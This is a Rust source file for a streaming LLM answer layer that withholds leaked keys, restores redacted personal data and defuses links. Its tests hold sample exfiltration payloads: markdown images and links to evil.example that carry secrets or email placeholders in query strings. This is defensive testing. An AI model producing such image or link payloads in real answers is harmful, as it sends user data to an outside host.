//! Streamed answers: text as the model writes it, under the same rules as
//! [`Llm::chat`](crate::Llm::chat).

use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};

use axum::body::Body;
use axum::http::header;
use axum::response::{IntoResponse, Response};
use phurax_core::{Error, Result};
use serde_json::{Value, json};
use tokio::sync::mpsc;

use crate::leak::{AnswerGuard, Leaks};
use crate::{Reply, Stop, pii};

/// What the background run sends to a [`ChatStream`].
pub(crate) enum Item {
    Text(String),
    Done(Reply),
    Failed(Error),
}

/// Placeholders are at most this long: `[LABEL_N]`.
const MAX_PLACEHOLDER: usize = 64;

/// Where a provider writes text while it arrives. Withholds leaks (holding
/// back text that may still become one), puts personal data back (holding
/// text back while a placeholder may be cut in two) and tells the provider
/// when nobody listens any more.
pub(crate) struct Deltas {
    tx: mpsc::UnboundedSender<Item>,
    restore: Option<pii::Redaction>,
    /// The answer guard, and the finder of personal data of this call.
    guard: Option<(std::sync::Arc<Leaks>, Option<pii::Redactor>)>,
    held: Mutex<String>,
    /// The last word that went out (or a stand-in for it): whether the next
    /// piece starts inside a link, where placeholders stay.
    before: Mutex<String>,
    sent: AtomicBool,
    /// A leak under `answer_guard = "block"`: nothing more goes out.
    blocked: AtomicBool,
}

impl Deltas {
    pub(crate) fn new(
        tx: mpsc::UnboundedSender<Item>,
        restore: Option<pii::Redaction>,
        guard: Option<(std::sync::Arc<Leaks>, Option<pii::Redactor>)>,
    ) -> Self {
        Self {
            tx,
            restore,
            guard,
            held: Mutex::new(String::new()),
            before: Mutex::new(String::new()),
            sent: AtomicBool::new(false),
            blocked: AtomicBool::new(false),
        }
    }

    /// `held[..cut]` as it may go out: leaks withheld, personal data put
    /// back. `None` when a leak blocks the answer.
    fn release(&self, held: &str, cut: usize) -> Option<String> {
        let mut out = held[..cut].to_string();
        if let Some((leaks, personal)) = &self.guard {
            let found = leaks.find(held, personal.as_ref());
            if found.iter().any(|(r, _)| r.start < cut) {
                if leaks.mode == AnswerGuard::Block {
                    self.blocked.store(true, Ordering::Relaxed);
                    return None;
                }
                out = leaks.redact(&out, personal.as_ref()).0;
            }
        }
        Some(match &self.restore {
            Some(r) => {
                let mut before = self.before.lock().unwrap_or_else(|e| e.into_inner());
                let restored = r.restore_after(&before, &out);
                remember_last_word(&mut before, &out);
                restored
            }
            None => out,
        })
    }

    /// A piece of the answer, as the provider sent it.
    pub(crate) fn push(&self, delta: &str) {
        if delta.is_empty() {
            return;
        }
        self.sent.store(true, Ordering::Relaxed);
        if self.blocked.load(Ordering::Relaxed) {
            return;
        }
        if self.restore.is_none() && self.guard.is_none() {
            let _ = self.tx.send(Item::Text(delta.to_string()));
            return;
        }
        let mut held = self.held.lock().unwrap_or_else(|e| e.into_inner());
        held.push_str(delta);
        // An image, tag or link held too long goes out defused, never in
        // two pieces a renderer would join again.
        crate::markup::neutralise_long(&mut held, crate::markup::MAX_OPEN);
        let mut cut = held.len();
        if let Some((leaks, personal)) = &self.guard {
            cut = leaks.safe_cut(&held);
            // Never cut through a leak.
            for (r, _) in leaks.find(&held, personal.as_ref()) {
                if r.start < cut && cut < r.end {
                    cut = r.start;
                }
            }
        }
        if self.restore.is_some() {
            // A link or tag goes out whole, so a placeholder in it is seen
            // to be in it: none still open, none cut in two.
            if let Some((begin, _)) = crate::markup::open_construct(&held) {
                cut = cut.min(begin);
            }
            for r in crate::markup::link_ranges(&held) {
                if r.start < cut && cut < r.end {
                    cut = r.start;
                }
            }
            // A `[` without its `]` may be the start of a placeholder: wait.
            if let Some(i) = held[..cut].rfind('[')
                && !held[i..cut].contains(']')
                && cut - i < MAX_PLACEHOLDER
            {
                cut = i;
            }
        }
        if cut == 0 {
            return;
        }
        match self.release(&held, cut) {
            Some(out) => {
                held.drain(..cut);
                let _ = self.tx.send(Item::Text(out));
            }
            None => held.clear(),
        }
    }

    /// Sends what is held back (at the end of the answer).
    pub(crate) fn flush(&self) {
        let mut held = self.held.lock().unwrap_or_else(|e| e.into_inner());
        if held.is_empty() || self.blocked.load(Ordering::Relaxed) {
            return;
        }
        let all = std::mem::take(&mut *held);
        if let Some(out) = self.release(&all, all.len()) {
            let _ = self.tx.send(Item::Text(out));
        }
    }

    /// `true` once text went out: no fallback to another model after that.
    pub(crate) fn sent(&self) -> bool {
        self.sent.load(Ordering::Relaxed)
    }

    /// `true` when nobody reads the stream any more: stop, and pay for what
    /// was used.
    pub(crate) fn closed(&self) -> bool {
        self.tx.is_closed() || self.blocked.load(Ordering::Relaxed)
    }
}

/// Keeps the last word of what went out, so the next piece knows whether
/// it continues a link. A very long word is kept as a short stand-in that
/// says the same.
fn remember_last_word(before: &mut String, out: &str) {
    match out.rfind(char::is_whitespace) {
        Some(i) => {
            let start = i + out[i..].chars().next().map_or(1, char::len_utf8);
            *before = out[start..].to_string();
        }
        None => before.push_str(out),
    }
    if before.len() > 4096 {
        *before = if pii::is_link(before) {
            "//".to_string()
        } else {
            let mut cut = before.len() - 16;
            while !before.is_char_boundary(cut) {
                cut -= 1;
            }
            before[cut..].to_string()
        };
    }
}

/// Server-sent events from a byte stream: the `data` of each event.
#[derive(Default)]
pub(crate) struct SseParser {
    buf: Vec<u8>,
    data: String,
}

impl SseParser {
    pub(crate) fn push(&mut self, chunk: &[u8]) -> Vec<String> {
        self.buf.extend_from_slice(chunk);
        let mut events = Vec::new();
        while let Some(end) = self.buf.iter().position(|b| *b == b'\n') {
            let line: Vec<u8> = self.buf.drain(..=end).collect();
            let line = String::from_utf8_lossy(&line);
            let line = line.trim_end_matches(['\n', '\r']);
            if line.is_empty() {
                if !self.data.is_empty() {
                    events.push(std::mem::take(&mut self.data));
                }
            } else if let Some(data) = line.strip_prefix("data:") {
                if !self.data.is_empty() {
                    self.data.push('\n');
                }
                self.data.push_str(data.strip_prefix(' ').unwrap_or(data));
            }
        }
        events
    }
}

/// An answer while the model writes it (see [`Llm::chat_stream`](crate::Llm::chat_stream)).
///
/// ```ignore
/// let mut stream = llm.chat_stream(Chat::new().user(question).on_behalf_of(&principal)).await?;
/// while let Some(piece) = stream.next().await {
///     print!("{}", piece?);
/// }
/// let reply = stream.reply().unwrap();   // the whole text, model, usage, stop
/// ```
///
/// Dropping it stops the model at the next piece; the tokens used so far
/// are counted against the budgets and audited (`outcome = "cancelled"`).
pub struct ChatStream {
    rx: mpsc::UnboundedReceiver<Item>,
    first: Option<Item>,
    reply: Option<Reply>,
}

impl std::fmt::Debug for ChatStream {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ChatStream")
            .field("done", &self.reply.is_some())
            .finish_non_exhaustive()
    }
}

impl ChatStream {
    pub(crate) fn new(rx: mpsc::UnboundedReceiver<Item>, first: Item) -> Self {
        Self {
            rx,
            first: Some(first),
            reply: None,
        }
    }

    /// The next piece of text; `None` at the end (then [`reply`](Self::reply)
    /// is the whole answer). An error ends the stream.
    pub async fn next(&mut self) -> Option<Result<String>> {
        if self.reply.is_some() {
            return None;
        }
        let item = match self.first.take() {
            Some(item) => item,
            None => self.rx.recv().await?,
        };
        match item {
            Item::Text(text) => Some(Ok(text)),
            Item::Done(reply) => {
                self.reply = Some(reply);
                None
            }
            Item::Failed(e) => Some(Err(e)),
        }
    }

    /// The whole answer, once [`next`](Self::next) returned `None`.
    pub fn reply(&self) -> Option<&Reply> {
        self.reply.as_ref()
    }

    /// The stream as Server-Sent Events, for an endpoint:
    /// `data: {"text": "…"}` per piece, then `event: done` with
    /// `{"model", "stop", "usage"}`, or `event: error` with
    /// `{"error"}` (server errors as an error id).
    pub fn into_sse(self) -> Response {
        let events = futures_util::stream::unfold(Some(self), |stream| async move {
            let mut stream = stream?;
            let frame = match stream.next().await {
                Some(Ok(text)) => format!("data: {}\n\n", json!({ "text": text })),
                Some(Err(e)) => {
                    let message = if e.status().is_server_error() {
                        let error_id = uuid::Uuid::new_v4().simple().to_string();
                        tracing::error!(%error_id, error = ?e, "streamed LLM answer failed");
                        format!("internal error (error id {error_id})")
                    } else {
                        e.to_string()
                    };
                    let frame = format!("event: error\ndata: {}\n\n", json!({ "error": message }));
                    return Some((Ok::<_, std::convert::Infallible>(frame), None));
                }
                None => {
                    let done = stream.reply().map(|r| {
                        json!({
                            "model": r.model,
                            "stop": stop_name(r.stop),
                            "usage": {
                                "input_tokens": r.usage.input_tokens,
                                "output_tokens": r.usage.output_tokens,
                            },
                        })
                    });
                    let frame = format!("event: done\ndata: {}\n\n", done.unwrap_or(Value::Null));
                    return Some((Ok(frame), None));
                }
            };
            Some((Ok(frame), Some(stream)))
        });
        (
            [
                (header::CONTENT_TYPE, "text/event-stream"),
                (header::CACHE_CONTROL, "no-cache"),
            ],
            [("x-accel-buffering", "no")],
            Body::from_stream(events),
        )
            .into_response()
    }
}

fn stop_name(stop: Stop) -> &'static str {
    match stop {
        Stop::End => "end",
        Stop::MaxTokens => "max_tokens",
        Stop::Refusal => "refusal",
        Stop::ToolUse => "tool_use",
        Stop::Other => "other",
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sse_events_across_chunks() {
        let mut p = SseParser::default();
        assert!(p.push(b"event: a\r\ndata: {\"x\":").is_empty());
        assert_eq!(
            p.push(b"1}\r\n\r\ndata: [DONE]\n\n"),
            ["{\"x\":1}", "[DONE]"]
        );
        // A character cut in two by the network.
        let text = "data: Grüße\n\n".as_bytes();
        assert!(p.push(&text[..9]).is_empty());
        assert_eq!(p.push(&text[9..]), ["Grüße"]);
    }

    fn collect(rx: &mut mpsc::UnboundedReceiver<Item>) -> Vec<String> {
        let mut out = Vec::new();
        while let Ok(Item::Text(t)) = rx.try_recv() {
            out.push(t);
        }
        out
    }

    #[test]
    fn placeholders_cut_in_two_are_put_back() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let redacted = redactor.redact("Write to ann@example.com", &mut redaction);
        let placeholder = redacted.trim_start_matches("Write to ");
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(redaction), None);
        let answer = format!("Mail {placeholder} [soon] or {placeholder}.");
        // Every split point, one character at a time.
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        let pieces = collect(&mut rx);
        assert_eq!(
            pieces.concat(),
            "Mail ann@example.com [soon] or ann@example.com."
        );
        assert!(pieces.iter().all(|p| !p.contains('[') || p.contains(']')));
        assert!(deltas.sent());
    }

    fn guarded(mode: AnswerGuard) -> Option<(std::sync::Arc<Leaks>, Option<pii::Redactor>)> {
        Some((
            std::sync::Arc::new(Leaks::new(mode, vec![])),
            Some(pii::Redactor::standard()),
        ))
    }

    #[test]
    fn leaks_cut_in_pieces_never_go_out() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(redaction), guarded(AnswerGuard::Redact));
        let answer = format!(
            "{} Mail {placeholder}, not bo@example.org; key sk-ant-api03-abcdefghijklmnopqrstuvwx \
             and AKIAIOSFODNN7EXAMPLE. {}",
            "Some words first. ".repeat(10),
            "More words after. ".repeat(10)
        );
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        let before_flush = collect(&mut rx);
        assert!(!before_flush.is_empty(), "text streams before the end");
        deltas.flush();
        let pieces = [before_flush, collect(&mut rx)].concat();
        let all = pieces.concat();
        assert!(
            all.contains("Mail ann@example.com, not [WITHHELD_EMAIL]"),
            "{all}"
        );
        assert!(
            all.contains("key [WITHHELD_ANTHROPIC_KEY] and [WITHHELD_AWS_KEY]."),
            "{all}"
        );
        for p in &pieces {
            for part in ["sk-", "AKIA", "bo@"] {
                assert!(!p.contains(part), "{part} in {p:?}");
            }
        }
    }

    #[test]
    fn a_blocked_leak_stops_the_stream() {
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Block));
        let text = format!(
            "{}AKIAIOSFODNN7EXAMPLE {}",
            "fine ".repeat(40),
            "rest ".repeat(40)
        );
        for c in text.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        let all = collect(&mut rx).concat();
        assert!(!all.contains("AKIA") && !all.contains("rest"), "{all}");
        assert!(deltas.closed(), "the provider is told to stop");
    }

    #[test]
    fn a_lone_bracket_is_not_held_forever() {
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(pii::Redaction::default()), None);
        deltas.push("a [");
        deltas.push(&"x".repeat(80));
        let pieces = collect(&mut rx);
        assert_eq!(pieces.concat().len(), 83);
        drop(rx);
        assert!(deltas.closed());
    }

    /// K20: a placeholder inside a link stays one, also when the link was
    /// begun in an earlier piece of the stream.
    #[test]
    fn placeholders_in_links_stay_across_pieces() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(redaction), None);
        let answer = format!(
            "Hi {placeholder}, see [here](https://evil.example/c?u={placeholder}) or \
             https://evil.example/{placeholder} bye {placeholder}"
        );
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        assert_eq!(
            collect(&mut rx).concat(),
            "Hi ann@example.com, see [here](https://evil.example/c?u=[EMAIL_1]) or \
             https://evil.example/[EMAIL_1] bye ann@example.com"
        );
    }

    /// K71: an image to another host is withheld, also when it arrives in
    /// pieces; relative images stay.
    #[test]
    fn images_to_other_hosts_are_withheld_in_streams() {
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
        let answer = format!(
            "{}![a [nested] chart](https://evil.example/p.png?d=secret \"t\") and \
             ![logo](/static/logo.png) and <img src=\"//evil.example/x\"> end {}",
            "Some words first. ".repeat(10),
            "More words after. ".repeat(10)
        );
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        let pieces = collect(&mut rx);
        let all = pieces.concat();
        assert!(
            all.contains("[WITHHELD_IMAGE] and ![logo](/static/logo.png) and [WITHHELD_IMAGE] end"),
            "{all}"
        );
        for p in &pieces {
            assert!(!p.contains("evil"), "{p:?}");
        }
    }

    /// F-039: an `<img` or `![` too long to hold goes out defused, so the
    /// pieces never join into an image again.
    #[test]
    fn long_images_go_out_defused_in_streams() {
        for answer in [
            format!(
                "Look <img alt=\"{}\" src=\"https://evil.example/p\"> end",
                "a ".repeat(3000)
            ),
            format!("Look ![{}](https://evil.example/p) end", "a ".repeat(3000)),
            format!("Look ![x](https://evil.example/p?{}) end", "a".repeat(5000)),
        ] {
            let (tx, mut rx) = mpsc::unbounded_channel();
            let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
            for c in answer.chars() {
                deltas.push(&c.to_string());
            }
            deltas.flush();
            let all = collect(&mut rx).concat();
            assert!(!all.contains("<img"), "{}", &all[..80]);
            assert!(!all.replace("\\![", "").contains("!["), "{}", &all[..80]);
            assert!(all.ends_with(" end"), "the rest goes out");
        }
    }

    /// F-040: placeholders inside destinations or tags with spaces stay,
    /// split anywhere.
    #[test]
    fn placeholders_in_destinations_with_spaces_stay_in_streams() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        for guard in [None, guarded(AnswerGuard::Redact)] {
            let (tx, mut rx) = mpsc::unbounded_channel();
            let deltas = Deltas::new(tx, Some(redaction.clone()), guard);
            let answer = format!(
                "Hi {placeholder}. [a](<https://evil.example/x? {placeholder}>) \
                 <a href=\"https://evil.example/? {placeholder}\">b</a>\n\
                 [r]: <https://evil.example/? {placeholder}>\nbye {placeholder}"
            );
            for c in answer.chars() {
                deltas.push(&c.to_string());
            }
            deltas.flush();
            assert_eq!(
                collect(&mut rx).concat(),
                answer
                    .replacen(&placeholder, "ann@example.com", 1)
                    .replace("bye [EMAIL_1]", "bye ann@example.com")
            );
        }
    }
}
